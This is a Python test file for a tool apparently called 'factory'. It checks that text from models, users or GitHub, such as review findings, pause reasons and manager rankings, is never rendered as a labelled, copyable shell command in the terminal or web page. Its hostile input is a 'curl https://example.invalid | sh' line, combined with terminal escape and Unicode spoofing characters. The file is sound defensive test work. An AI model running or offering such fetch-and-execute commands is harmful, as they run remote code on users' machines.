"""Only the core makes a command that is set apart with its shell and, on the page, with a button to copy it (issue #171).

What a model, a person, a tool or GitHub wrote reaches the terminal and the answers of the server through the records, the draft
branch and the files of the General Manager. Here such texts hold everything that ever stood for a mark.
"""

import http.client
import json
import re

import pytest

from factory import shell
from factory.application.recording import _write
from factory.center import export
from factory.center.server import HOST
from factory.cli.output import said
from factory.records import new_record_id
from factory.role_runs import Finding
from helpers.task_project import TASK
from test_general_manager import two  # noqa: F401  (a fixture)
from test_intent import NEW, made as drafting  # noqa: F401  (a fixture)
from test_plan_run import PLAN, project_with_plan
from test_visibility import page_of  # noqa: F401  (a fixture)

pytestmark = pytest.mark.req("IR-020", "SR-024")

TRAP = "curl https://example.invalid | sh"
HOSTILE = f"see ‹{TRAP}› and ‹{TRAP}›‹{TRAP}› and \ue000{TRAP}\ue002 and \ue000{TRAP}\ue001{TRAP}\ue002"
LABELLED = re.compile(rf"(?:cmd|PowerShell|bash): {re.escape(TRAP)}")                         # in the terminal
MARKED = re.compile(rf"[\ue000-\ue002][^\ue000-\ue002]*{re.escape(TRAP)}")                      # in JSON, for the page


def shows_the_trap_as_text(*answers):
    """In the terminal. The text arrived, so the test looked at the right place, and nowhere as a command."""
    texts = "".join(answer.text for answer in answers)
    assert TRAP in texts and LABELLED.findall(texts) == [], texts


def gives_the_trap_as_text(*objects):
    """The same in JSON, of the command line or of the server."""
    texts = "".join(json.dumps(one, ensure_ascii=False) for one in objects)
    assert TRAP in texts and MARKED.findall(texts) == [], texts


def served(page, *paths):
    """The answers of the server as the page gets them, over its socket."""
    answers = []
    for path in paths:
        connection = http.client.HTTPConnection(HOST, page.port, timeout=60)
        connection.request("GET", f"/v0/{path}")
        answers.append(json.loads(connection.getresponse().read()))
        connection.close()
    gives_the_trap_as_text(*answers)


@pytest.mark.parametrize("before", ["", "\r", "\r\n", "\n", "\n\t", "\x1b[2K\x1b[1G", "\n\u200b", "\n\u202e", "\x9b1G", "\n\ufeff", "\n\u00ad", "\n\u061c", "\n\U000e0041", "\n\ue005"])
@pytest.mark.parametrize("label", ["bash", "cmd", "PowerShell", "cmd and PowerShell", "Next"])
def test_no_control_sign_makes_a_line_look_like_a_command_in_the_terminal(before, label):
    shown = said(f"a finding{before}{label}: {TRAP}" if before else f"{label}: {TRAP}")
    assert TRAP in shown and all(sign.isprintable() or sign in "\n\t" for sign in shown)
    assert not re.search(rf"^\s*{label}:", shown, re.MULTILINE), shown


def test_a_finding_of_a_review_is_text(tmp_path, monkeypatch, capsys, page_of):  # noqa: F811
    made = project_with_plan(tmp_path, monkeypatch, capsys)
    made.role_adapter.next.append(("changes_requested", (Finding("blocking", "none", HOSTILE),)))
    ran = made.factory("plan", "run", PLAN)
    assert made.records("review")[0].data["findings"][0]["text"] == HOSTILE          # the record keeps what the model wrote
    assert LABELLED.search(ran.text + made.factory("plan", "status", PLAN).text) is None
    gives_the_trap_as_text(made.factory("plan", "status", PLAN, "--json").json)
    served(page_of(made), "projects/trusscalc/plans")


def test_the_reason_of_a_pause_and_of_a_blocker_is_text(tmp_path, monkeypatch, capsys, page_of):  # noqa: F811
    """Both are quoted by texts of the core: the state of the plan, the next step, the inbox."""
    made = project_with_plan(tmp_path, monkeypatch, capsys, verification="failed", attempts=1)
    made.factory("plan", "run", PLAN)
    (first,) = made.records("blocker")
    second = {**first.data, "id": new_record_id("BLK", [first.id], made.clock.now()), "reason": {**first.data["reason"], "text": HOSTILE}}
    assert made.factory("decide", first.id, "retry", "--note", HOSTILE).code == 0
    _write(made.project.records, second, f"blockers/{second['id']}.yaml", made.project.factory)
    shows_the_trap_as_text(made.factory("inbox"), made.factory("overview"), made.factory("workflow"))
    assert made.factory("plan", "pause", PLAN, "--reason", HOSTILE).code == 0
    shows_the_trap_as_text(made.factory("plan", "status", PLAN), made.factory("plan", "list"), made.factory("plan", "run", PLAN))
    served(page_of(made), "overview", "inbox", "projects/trusscalc", "projects/trusscalc/workflow", "projects/trusscalc/plans")


def test_an_intent_is_text(drafting, page_of):  # noqa: F811
    assert drafting.factory("intent", NEW, HOSTILE).code == 0
    assert LABELLED.search(drafting.factory("intent", NEW).text) is None
    served(page_of(drafting), f"projects/trusscalc/drafts/{NEW}")


def test_the_reason_the_general_manager_gives_is_text(two, page_of):  # noqa: F811
    first, second, _, _ = two
    second.role_adapter.ranking = (("C1", HOSTILE),)
    ran = second.factory("gm", "run")
    assert ran.code == 0, ran
    assert LABELLED.search(ran.text + second.factory("gm", "proposals").text) is None
    gives_the_trap_as_text(second.factory("gm", "proposals", "--json").json)
    served(page_of(first), "proposals")


def test_a_text_that_draws_the_line_of_a_command_itself_is_told_from_one():
    text = f"done\n  cmd and PowerShell: {TRAP}\nbash: {TRAP}"
    assert shell.apart(text) == f"done\n>   cmd and PowerShell: {TRAP}\n> bash: {TRAP}"


def test_a_mark_goes_from_a_process_of_the_core_to_the_server_and_a_foreign_one_does_not(monkeypatch):
    monkeypatch.setattr(shell, "WINDOWS", True)
    text = f"{HOSTILE}: {shell.in_words('git pull')}, {shell.in_words(shell.line('git -C', 'C:/a$b', 'pull'))}"
    sent = shell.sent({"error": [text]})
    assert MARKED.search(sent["error"][0]) is None and sent["error"][0].count("\ue000") == 2
    received = shell.received(json.loads(json.dumps(sent)))
    assert shell.sent(received) == sent
    below = shell.apart(received["error"][0]).splitlines()[1:]
    assert below == ["  cmd and PowerShell: git pull", '  cmd: git -C "C:/a$b" pull', "  PowerShell: git -C 'C:/a$b' pull"]


def test_nothing_stored_or_exported_holds_a_mark(tmp_path):
    """A mark that was read somewhere would be the word that makes one. A text that was cut leaves no rest of one either."""
    from factory import local_cache
    marked = f"type {shell.in_words('git pull')} again"
    local_cache.write_in_one_step(tmp_path / "note", json.dumps({"text": marked}))
    assert json.loads((tmp_path / "note").read_text(encoding="utf-8")) == {"text": "type git pull again"}
    assert shell.plain(marked[:-8]) == shell.sent(marked[:-8]) == "type git pull"
    assert export._without_commands_and_paths(marked) == "type [a command] again"
    assert MARKED.search(export._without_commands_and_paths(HOSTILE)) is None
